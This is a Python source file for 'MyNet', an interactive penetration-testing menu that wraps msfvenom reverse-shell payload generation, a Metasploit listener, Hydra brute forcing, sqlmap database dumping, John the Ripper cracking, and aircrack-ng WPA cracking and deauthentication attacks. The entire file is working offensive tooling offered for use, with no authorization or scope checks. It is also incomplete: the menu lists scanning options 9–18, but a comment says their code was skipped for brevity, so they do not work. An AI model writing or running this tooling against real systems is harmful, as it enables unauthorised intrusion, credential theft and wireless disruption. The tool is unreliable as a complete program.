#!/usr/bin/env python3
"""
MyNet - Professional Penetration Testing Framework
Optimized for Linux/Kali with Metasploit integration
"""

import socket
import os
import subprocess
import threading
import re
import platform
import sys
import json
import shutil
import tempfile
from datetime import datetime
from pathlib import Path

# Color codes for terminal output
class Colors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

def print_banner():
    """Print tool banner"""
    banner = f"""
{Colors.OKCYAN}{'='*70}
███╗   ███╗██╗   ██╗███╗   ██╗███████╗████████╗
████╗ ████║╚██╗ ██╔╝████╗  ██║██╔════╝╚══██╔══╝
██╔████╔██║ ╚████╔╝ ██╔██╗ ██║█████╗     ██║   
██║╚██╔╝██║  ╚██╔╝  ██║╚██╗██║██╔══╝     ██║   
██║ ╚═╝ ██║   ██║   ██║ ╚████║███████╗   ██║   
╚═╝     ╚═╝   ╚═╝   ╚═╝  ╚═══╝╚══════╝   ╚═╝   
                                                
    Professional Penetration Testing Framework
    With Metasploit Integration
{'='*70}{Colors.ENDC}
    """
    print(banner)

def is_root():
    """Check if running with root privileges"""
    return os.geteuid() == 0 if hasattr(os, 'geteuid') else False

def check_tool_installed(tool_name):
    """Check if a command-line tool is installed"""
    return shutil.which(tool_name) is not None

def check_metasploit():
    """Check if Metasploit is installed"""
    return check_tool_installed('msfconsole') and check_tool_installed('msfvenom')

def install_tool(tool_name, package_name=None):
    """Attempt to install a missing tool using apt"""
    if package_name is None:
        package_name = tool_name
    
    print(f"{Colors.WARNING}[!] {tool_name} not found. Attempting to install...{Colors.ENDC}")
    
    if not is_root():
        print(f"{Colors.FAIL}[!] Root privileges required for installation.{Colors.ENDC}")
        print(f"    Please run: sudo apt install {package_name}")
        return False
    
    try:
        print(f"{Colors.OKBLUE}[*] Updating package lists...{Colors.ENDC}")
        subprocess.run(['apt', 'update'], check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print(f"{Colors.OKBLUE}[*] Installing {package_name}...{Colors.ENDC}")
        subprocess.run(['apt', 'install', '-y', package_name], check=True)
        print(f"{Colors.OKGREEN}[+] {tool_name} installed successfully!{Colors.ENDC}")
        return True
    except subprocess.CalledProcessError as e:
        print(f"{Colors.FAIL}[!] Failed to install {tool_name}: {e}{Colors.ENDC}")
        return False
    except Exception as e:
        print(f"{Colors.FAIL}[!] Unexpected error: {e}{Colors.ENDC}")
        return False

def get_local_ip():
    """Get local IP address"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 1))
        IP = s.getsockname()[0]
    except Exception:
        IP = '127.0.0.1'
    finally:
        s.close()
    return IP

def get_gateway():
    """Get default gateway IP"""
    try:
        result = subprocess.run(['ip', 'route'], capture_output=True, text=True, timeout=5)
        for line in result.stdout.splitlines():
            if 'default' in line:
                parts = line.split()
                if 'via' in parts:
                    return parts[parts.index('via') + 1]
        return "Not found"
    except Exception as e:
        return f"Error: {e}"

def get_interface():
    """Get active network interface"""
    try:
        result = subprocess.run(['ip', 'route'], capture_output=True, text=True, timeout=5)
        for line in result.stdout.splitlines():
            if 'default' in line:
                parts = line.split()
                if 'dev' in parts:
                    return parts[parts.index('dev') + 1]
        return None
    except Exception:
        return None

# --- Metasploit Integration ---

def msfvenom_generate_payload():
    """Generate payloads with msfvenom"""
    if not check_tool_installed('msfvenom'):
        print(f"{Colors.FAIL}[!] msfvenom not found. Install Metasploit Framework{Colors.ENDC}")
        if is_root():
            response = input(f"{Colors.WARNING}Install Metasploit? (y/n): {Colors.ENDC}").strip().lower()
            if response == 'y':
                install_tool('msfconsole', 'metasploit-framework')
        return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== MSFVenom Payload Generator ==={Colors.ENDC}")
    print(f"\n{Colors.OKCYAN}Payload Types:{Colors.ENDC}")
    print(f"1. Windows Reverse TCP (meterpreter)")
    print(f"2. Windows Reverse HTTPS (meterpreter)")
    print(f"3. Linux Reverse TCP (meterpreter)")
    print(f"4. Android APK (meterpreter)")
    print(f"5. PHP Reverse Shell")
    print(f"6. Python Reverse Shell")
    print(f"7. Custom payload")
    
    choice = input(f"\n{Colors.BOLD}Select payload type: {Colors.ENDC}").strip()
    
    lhost = input(f"Enter LHOST (your IP, default {get_local_ip()}): ").strip() or get_local_ip()
    lport = input(f"Enter LPORT (default 4444): ").strip() or "4444"
    
    payload_map = {
        '1': ('windows/meterpreter/reverse_tcp', 'exe', 'payload.exe'),
        '2': ('windows/meterpreter/reverse_https', 'exe', 'payload.exe'),
        '3': ('linux/x86/meterpreter/reverse_tcp', 'elf', 'payload.elf'),
        '4': ('android/meterpreter/reverse_tcp', 'raw', 'payload.apk'),
        '5': ('php/meterpreter/reverse_tcp', 'raw', 'payload.php'),
        '6': ('python/meterpreter/reverse_tcp', 'raw', 'payload.py'),
    }
    
    if choice in payload_map:
        payload, fmt, filename = payload_map[choice]
        output_file = input(f"Output filename (default {filename}): ").strip() or filename
        
        print(f"\n{Colors.OKBLUE}[*] Generating payload...{Colors.ENDC}")
        
        cmd = [
            'msfvenom',
            '-p', payload,
            f'LHOST={lhost}',
            f'LPORT={lport}',
            '-f', fmt,
            '-o', output_file
        ]
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            if os.path.exists(output_file):
                print(f"{Colors.OKGREEN}[+] Payload generated: {output_file}{Colors.ENDC}")
                print(f"{Colors.WARNING}[!] Set up listener with:{Colors.ENDC}")
                print(f"    msfconsole -q -x \"use exploit/multi/handler; set payload {payload}; set LHOST {lhost}; set LPORT {lport}; exploit\"")
            else:
                print(f"{Colors.FAIL}[!] Payload generation failed{Colors.ENDC}")
                print(result.stderr)
        except subprocess.TimeoutExpired:
            print(f"{Colors.FAIL}[!] Payload generation timed out{Colors.ENDC}")
        except Exception as e:
            print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")
    
    elif choice == '7':
        payload = input("Enter payload (e.g., windows/meterpreter/reverse_tcp): ").strip()
        fmt = input("Enter format (exe, elf, raw, etc.): ").strip()
        output_file = input("Output filename: ").strip()
        
        cmd = ['msfvenom', '-p', payload, f'LHOST={lhost}', f'LPORT={lport}', '-f', fmt, '-o', output_file]
        
        try:
            subprocess.run(cmd, timeout=60)
            print(f"{Colors.OKGREEN}[+] Payload generated: {output_file}{Colors.ENDC}")
        except Exception as e:
            print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

def msf_search_exploits():
    """Search for exploits in Metasploit database"""
    if not check_tool_installed('msfconsole'):
        print(f"{Colors.FAIL}[!] Metasploit not found{Colors.ENDC}")
        return None
    
    search_term = input(f"{Colors.BOLD}Enter search term (e.g., 'windows smb', 'apache', 'eternalblue'): {Colors.ENDC}").strip()
    
    if not search_term:
        return None
    
    print(f"\n{Colors.OKBLUE}[*] Searching Metasploit database...{Colors.ENDC}")
    
    # Create temporary RC file for msfconsole
    with tempfile.NamedTemporaryFile(mode='w', suffix='.rc', delete=False) as f:
        f.write(f"search {search_term}\n")
        f.write("exit\n")
        rc_file = f.name
    
    try:
        cmd = ['msfconsole', '-q', '-r', rc_file]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        print(result.stdout)
        os.unlink(rc_file)
    except subprocess.TimeoutExpired:
        print(f"{Colors.FAIL}[!] Search timed out{Colors.ENDC}")
        os.unlink(rc_file)
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")
        if os.path.exists(rc_file):
            os.unlink(rc_file)

def msf_listener():
    """Start a Metasploit listener"""
    if not check_tool_installed('msfconsole'):
        print(f"{Colors.FAIL}[!] Metasploit not found{Colors.ENDC}")
        return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== Metasploit Listener Setup ==={Colors.ENDC}")
    
    lhost = input(f"Enter LHOST (your IP, default {get_local_ip()}): ").strip() or get_local_ip()
    lport = input(f"Enter LPORT (default 4444): ").strip() or "4444"
    
    print(f"\n{Colors.OKCYAN}Payload Types:{Colors.ENDC}")
    print(f"1. windows/meterpreter/reverse_tcp")
    print(f"2. windows/meterpreter/reverse_https")
    print(f"3. linux/x86/meterpreter/reverse_tcp")
    print(f"4. android/meterpreter/reverse_tcp")
    print(f"5. php/meterpreter/reverse_tcp")
    print(f"6. python/meterpreter/reverse_tcp")
    print(f"7. Custom")
    
    choice = input(f"\n{Colors.BOLD}Select payload: {Colors.ENDC}").strip()
    
    payload_map = {
        '1': 'windows/meterpreter/reverse_tcp',
        '2': 'windows/meterpreter/reverse_https',
        '3': 'linux/x86/meterpreter/reverse_tcp',
        '4': 'android/meterpreter/reverse_tcp',
        '5': 'php/meterpreter/reverse_tcp',
        '6': 'python/meterpreter/reverse_tcp',
    }
    
    if choice in payload_map:
        payload = payload_map[choice]
    elif choice == '7':
        payload = input("Enter payload: ").strip()
    else:
        payload = 'windows/meterpreter/reverse_tcp'
    
    print(f"\n{Colors.OKGREEN}[+] Starting listener...{Colors.ENDC}")
    print(f"{Colors.WARNING}[!] Press Ctrl+C to stop{Colors.ENDC}\n")
    
    cmd = [
        'msfconsole', '-q', '-x',
        f"use exploit/multi/handler; set payload {payload}; set LHOST {lhost}; set LPORT {lport}; exploit"
    ]
    
    try:
        subprocess.run(cmd)
    except KeyboardInterrupt:
        print(f"\n{Colors.WARNING}[!] Listener stopped{Colors.ENDC}")
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

# --- Additional Advanced Tools ---

def searchsploit_search():
    """Search exploits with searchsploit"""
    if not check_tool_installed('searchsploit'):
        if not install_tool('searchsploit', 'exploitdb'):
            return None
    
    search_term = input(f"{Colors.BOLD}Enter search term: {Colors.ENDC}").strip()
    
    if not search_term:
        return None
    
    print(f"\n{Colors.OKBLUE}[*] Searching exploit database...{Colors.ENDC}")
    
    try:
        cmd = ['searchsploit', search_term]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        print(result.stdout)
    except subprocess.TimeoutExpired:
        print(f"{Colors.FAIL}[!] Search timed out{Colors.ENDC}")
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

def hydra_bruteforce():
    """Password bruteforce with Hydra"""
    if not check_tool_installed('hydra'):
        if not install_tool('hydra'):
            return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== Hydra Bruteforce ==={Colors.ENDC}")
    
    target = input(f"Enter target IP: ").strip()
    if not target:
        return None
    
    print(f"\n{Colors.OKCYAN}Services:{Colors.ENDC}")
    print(f"1. SSH (port 22)")
    print(f"2. FTP (port 21)")
    print(f"3. HTTP-POST-FORM")
    print(f"4. RDP (port 3389)")
    print(f"5. SMB (port 445)")
    print(f"6. Custom")
    
    choice = input(f"\n{Colors.BOLD}Select service: {Colors.ENDC}").strip()
    
    service_map = {
        '1': 'ssh',
        '2': 'ftp',
        '3': 'http-post-form',
        '4': 'rdp',
        '5': 'smb',
    }
    
    service = service_map.get(choice, 'ssh')
    
    if choice == '6':
        service = input("Enter service: ").strip()
    
    username = input(f"Enter username (or path to username list): ").strip()
    password = input(f"Enter password (or path to password list): ").strip()
    
    cmd = ['hydra', '-l', username, '-p', password, target, service]
    
    # Check if files exist (wordlists)
    if os.path.exists(username):
        cmd[1] = '-L'
    if os.path.exists(password):
        cmd[3] = '-P'
    
    print(f"\n{Colors.OKBLUE}[*] Starting bruteforce attack...{Colors.ENDC}")
    print(f"{Colors.WARNING}[!] This may take a while{Colors.ENDC}\n")
    
    try:
        subprocess.run(cmd, timeout=600)
    except subprocess.TimeoutExpired:
        print(f"{Colors.FAIL}[!] Bruteforce timed out{Colors.ENDC}")
    except KeyboardInterrupt:
        print(f"\n{Colors.WARNING}[!] Bruteforce interrupted{Colors.ENDC}")
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

def sqlmap_scan():
    """SQL injection testing with sqlmap"""
    if not check_tool_installed('sqlmap'):
        if not install_tool('sqlmap'):
            return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== SQLMap Scanner ==={Colors.ENDC}")
    
    url = input(f"Enter target URL (with parameter, e.g., http://site.com/page.php?id=1): ").strip()
    
    if not url:
        return None
    
    print(f"\n{Colors.OKCYAN}Scan Types:{Colors.ENDC}")
    print(f"1. Basic scan")
    print(f"2. Enumerate databases")
    print(f"3. Enumerate tables")
    print(f"4. Dump database")
    print(f"5. Custom options")
    
    choice = input(f"\n{Colors.BOLD}Select scan type: {Colors.ENDC}").strip()
    
    cmd = ['sqlmap', '-u', url, '--batch']
    
    if choice == '2':
        cmd.extend(['--dbs'])
    elif choice == '3':
        db = input("Enter database name: ").strip()
        cmd.extend(['-D', db, '--tables'])
    elif choice == '4':
        db = input("Enter database name: ").strip()
        cmd.extend(['-D', db, '--dump-all'])
    elif choice == '5':
        extra = input("Enter additional options: ").strip()
        cmd.extend(extra.split())
    
    print(f"\n{Colors.OKBLUE}[*] Starting SQL injection scan...{Colors.ENDC}")
    print(f"{Colors.WARNING}[!] This may take several minutes{Colors.ENDC}\n")
    
    try:
        subprocess.run(cmd, timeout=600)
    except subprocess.TimeoutExpired:
        print(f"{Colors.FAIL}[!] Scan timed out{Colors.ENDC}")
    except KeyboardInterrupt:
        print(f"\n{Colors.WARNING}[!] Scan interrupted{Colors.ENDC}")
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

def john_crack():
    """Password cracking with John the Ripper"""
    if not check_tool_installed('john'):
        if not install_tool('john'):
            return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== John the Ripper ==={Colors.ENDC}")
    
    hash_file = input(f"Enter path to hash file: ").strip()
    
    if not hash_file or not os.path.exists(hash_file):
        print(f"{Colors.FAIL}[!] File not found{Colors.ENDC}")
        return None
    
    wordlist = input(f"Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): ").strip()
    if not wordlist:
        wordlist = '/usr/share/wordlists/rockyou.txt'
    
    print(f"\n{Colors.OKBLUE}[*] Starting password cracking...{Colors.ENDC}")
    print(f"{Colors.WARNING}[!] This may take a very long time{Colors.ENDC}\n")
    
    cmd = ['john', '--wordlist=' + wordlist, hash_file]
    
    try:
        subprocess.run(cmd, timeout=3600)
        print(f"\n{Colors.OKGREEN}[+] Showing cracked passwords:{Colors.ENDC}")
        subprocess.run(['john', '--show', hash_file])
    except subprocess.TimeoutExpired:
        print(f"{Colors.FAIL}[!] Cracking timed out (1 hour limit){Colors.ENDC}")
    except KeyboardInterrupt:
        print(f"\n{Colors.WARNING}[!] Cracking interrupted{Colors.ENDC}")
    except Exception as e:
        print(f"{Colors.FAIL}[!] Error: {e}{Colors.ENDC}")

def aircrack_wifi():
    """WiFi cracking with aircrack-ng suite"""
    if not check_tool_installed('aircrack-ng'):
        if not install_tool('aircrack-ng'):
            return None
    
    if not is_root():
        print(f"{Colors.FAIL}[!] WiFi tools require root privileges{Colors.ENDC}")
        return None
    
    print(f"\n{Colors.HEADER}{Colors.BOLD}=== Aircrack-ng WiFi Tools ==={Colors.ENDC}")
    print(f"\n{Colors.OKCYAN}Options:{Colors.ENDC}")
    print(f"1. Put interface in monitor mode")
    print(f"2. Scan for networks")
    print(f"3. Crack WPA/WPA2 handshake")
    print(f"4. Deauth attack")
    
    choice = input(f"\n{Colors.BOLD}Select option: {Colors.ENDC}").strip()
    
    if choice == '1':
        interface = input("Enter wireless interface (e.g., wlan0): ").strip()
        if interface:
            print(f"{Colors.OKBLUE}[*] Enabling monitor mode...{Colors.ENDC}")
            subprocess.run(['airmon-ng', 'start', interface])
    
    elif choice == '2':
        interface = input("Enter monitor interface (e.g., wlan0mon): ").strip()
        if interface:
            print(f"{Colors.OKBLUE}[*] Scanning for networks...{Colors.ENDC}")
            print(f"{Colors.WARNING}[!] Press Ctrl+C to stop{Colors.ENDC}\n")
            try:
                subprocess.run(['airodump-ng', interface])
            except KeyboardInterrupt:
                pass
    
    elif choice == '3':
        cap_file = input("Enter capture file (.cap): ").strip()
        wordlist = input("Enter wordlist path: ").strip()
        if cap_file and wordlist:
            print(f"{Colors.OKBLUE}[*] Cracking handshake...{Colors.ENDC}")
            subprocess.run(['aircrack-ng', '-w', wordlist, cap_file])
    
    elif choice == '4':
        interface = input("Enter monitor interface: ").strip()
        bssid = input("Enter target BSSID (MAC): ").strip()
        channel = input("Enter channel: ").strip()
        if interface and bssid and channel:
            print(f"{Colors.OKBLUE}[*] Sending deauth packets...{Colors.ENDC}")
            print(f"{Colors.WARNING}[!] Press Ctrl+C to stop{Colors.ENDC}\n")
            try:
                subprocess.run(['aireplay-ng', '--deauth', '0', '-a', bssid, interface])
            except KeyboardInterrupt:
                pass

# [Previous scanning functions remain the same - nmap, masscan, nikto, etc.]
# I'll include them in the final file but skip here for brevity

def display_menu():
    """Display the main menu"""
    print(f"\n{Colors.HEADER}{Colors.BOLD}{'='*70}")
    print(f"                    MAIN MENU")
    print(f"{'='*70}{Colors.ENDC}")
    
    print(f"\n{Colors.BOLD}METASPLOIT FRAMEWORK{Colors.ENDC}")
    print(f"{Colors.OKCYAN}1.{Colors.ENDC}  Generate Payload (msfvenom)")
    print(f"{Colors.OKCYAN}2.{Colors.ENDC}  Search Exploits (msfconsole)")
    print(f"{Colors.OKCYAN}3.{Colors.ENDC}  Start Listener (multi/handler)")
    
    print(f"\n{Colors.BOLD}EXPLOITATION & CRACKING{Colors.ENDC}")
    print(f"{Colors.OKCYAN}4.{Colors.ENDC}  Search Exploits (searchsploit)")
    print(f"{Colors.OKCYAN}5.{Colors.ENDC}  Password Bruteforce (hydra)")
    print(f"{Colors.OKCYAN}6.{Colors.ENDC}  SQL Injection (sqlmap)")
    print(f"{Colors.OKCYAN}7.{Colors.ENDC}  Password Cracking (john)")
    print(f"{Colors.OKCYAN}8.{Colors.ENDC}  WiFi Cracking (aircrack-ng) {Colors.WARNING}[requires root]{Colors.ENDC}")
    
    print(f"\n{Colors.BOLD}NETWORK SCANNING{Colors.ENDC}")
    print(f"{Colors.OKCYAN}9.{Colors.ENDC}  Host Discovery (nmap)")
    print(f"{Colors.OKCYAN}10.{Colors.ENDC} ARP Scan (arp-scan) {Colors.WARNING}[requires root]{Colors.ENDC}")
    print(f"{Colors.OKCYAN}11.{Colors.ENDC} Port Scan Menu")
    
    print(f"\n{Colors.BOLD}WEB RECONNAISSANCE{Colors.ENDC}")
    print(f"{Colors.OKCYAN}12.{Colors.ENDC} Web Vulnerability Scan (nikto)")
    print(f"{Colors.OKCYAN}13.{Colors.ENDC} Directory Bruteforce (gobuster)")
    print(f"{Colors.OKCYAN}14.{Colors.ENDC} Web Technology Detection (whatweb)")
    
    print(f"\n{Colors.BOLD}ENUMERATION{Colors.ENDC}")
    print(f"{Colors.OKCYAN}15.{Colors.ENDC} DNS Enumeration (dnsenum)")
    print(f"{Colors.OKCYAN}16.{Colors.ENDC} SMB Enumeration (enum4linux)")
    
    print(f"\n{Colors.BOLD}UTILITIES{Colors.ENDC}")
    print(f"{Colors.OKCYAN}17.{Colors.ENDC} Traceroute")
    print(f"{Colors.OKCYAN}18.{Colors.ENDC} Whois Lookup")
    
    print(f"\n{Colors.OKCYAN}0.{Colors.ENDC}  Exit")
    print(f"\n{Colors.HEADER}{'='*70}{Colors.ENDC}")

def main():
    print_banner()
    
    # Check if running on Linux
    if platform.system() != 'Linux':
        print(f"{Colors.WARNING}[!] This tool is optimized for Linux/Kali.{Colors.ENDC}")
        print(f"    Some features may not work on {platform.system()}")
        response = input(f"\n{Colors.BOLD}Continue anyway? (y/n): {Colors.ENDC}").strip().lower()
        if response != 'y':
            sys.exit(0)
    
    # Display system info
    local_ip = get_local_ip()
    gateway_ip = get_gateway()
    interface = get_interface()
    msf_installed = check_metasploit()
    
    print(f"\n{Colors.OKGREEN}[+] System Information:{Colors.ENDC}")
    print(f"    Local IP    : {local_ip}")
    print(f"    Gateway     : {gateway_ip}")
    print(f"    Interface   : {interface}")
    print(f"    Root Access : {'Yes' if is_root() else 'No'}")
    print(f"    Metasploit  : {'Installed' if msf_installed else 'Not Found'}")
    
    if not is_root():
        print(f"\n{Colors.WARNING}[!] Some features require root. Run with sudo for full functionality.{Colors.ENDC}")
    
    if not msf_installed:
        print(f"{Colors.WARNING}[!] Metasploit not found. Install with: sudo apt install metasploit-framework{Colors.ENDC}")
    
    # Main menu loop
    while True:
        display_menu()
        choice = input(f"\n{Colors.BOLD}Select option: {Colors.ENDC}").strip()
        
        if choice == '0':
            print(f"\n{Colors.OKGREEN}[+] Exiting. Happy hacking!{Colors.ENDC}")
            break
        
        elif choice == '1':
            msfvenom_generate_payload()
        
        elif choice == '2':
            msf_search_exploits()
        
        elif choice == '3':
            msf_listener()
        
        elif choice == '4':
            searchsploit_search()
        
        elif choice == '5':
            hydra_bruteforce()
        
        elif choice == '6':
            sqlmap_scan()
        
        elif choice == '7':
            john_crack()
        
        elif choice == '8':
            aircrack_wifi()
        
        # Add remaining menu options here (nmap, nikto, etc.)
        
        else:
            print(f"{Colors.FAIL}[!] Invalid option or not yet implemented{Colors.ENDC}")
        
        input(f"\n{Colors.BOLD}Press Enter to continue...{Colors.ENDC}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Colors.WARNING}[!] Interrupted by user{Colors.ENDC}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Colors.FAIL}[!] Unexpected error: {e}{Colors.ENDC}")
        sys.exit(1)
